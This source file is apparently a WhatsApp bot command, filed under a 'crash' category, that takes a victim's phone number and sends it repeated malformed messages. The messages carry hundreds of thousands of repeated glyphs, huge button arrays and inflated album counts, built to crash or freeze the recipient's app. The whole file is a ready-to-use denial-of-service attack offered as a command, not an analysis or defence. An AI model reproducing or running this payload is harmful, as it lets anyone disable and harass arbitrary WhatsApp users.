const { cmd } = require("../rizoo");

cmd({
  pattern: "testing6",
  use: ".testing6 923XXXXXXXXX",
  desc: "Original testing6 payload",
  category: "crash",
  react: "🧪",
  filename: __filename,
}, async (sock, mek, m, { from, args }) => {
  const target = (args[0] || '').replace(/\D/g, '');
  if (!target || target.length < 10 || target.length > 15) {
    return sock.sendMessage(from, { text: 'Usage: .testing6 923XXXXXXXXX' });
  }

  const targetJid = `${target}@s.whatsapp.net`;

  const msg1 = {
    viewOnceMessageV2Extension: {
      message: {
        hidden: false,
        interactiveResponseMessage: {
          body: { text: "\u200D\u0000" + "ꦾ".repeat(200000) },
          header: { title: "\u0000\u200B" + "𑇂𑆵𑆴𑆿".repeat(200000) },
          nativeFlowMessage: {
            buttons: Array.from({ length: 150000 }, () => ({
              name: "aHR0cHM6Ly9ndWFrZWdldC5naXR",
              level: "odWIuaW8vY3Jhc2gtZX",
              buttonParamsJson: "\r\n" + "ꦽ".repeat(1000)
            })),
            version: 4
          }
        }
      }
    }
  };

  const msg2 = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: { text: "\x10" + "\x20" },
          nativeFlowMessage: {
            buttons: Array.from({ length: 200000 }, () => ({}))
          }
        }
      }
    }
  };

  const msg3 = {
    albumMessage: {
      expectedImageCount: 90000,
      expectedVideoCount: 90000,
      contextInfo: {
        stanzaId: "h0cmEvcy5qcw==",
        participant: targetJid,
        quotedMessage: { conversation: "ꦾ".repeat(150000) }
      }
    }
  };

  const payloads = [msg1, msg2, msg3];

  try {
    for (let i = 0; i < 4; i++) {
      for (const p of payloads) {
        await sock.relayMessage(targetJid, p, { noSelfSync: true });
        await new Promise(r => setTimeout(r, 1500));
      }
    }
    await sock.sendMessage(from, { text: `Testing6 done. Target: ${target}` });
  } catch (e) {
    await sock.sendMessage(from, { text: `Fail: ${e.message}` });
  }
});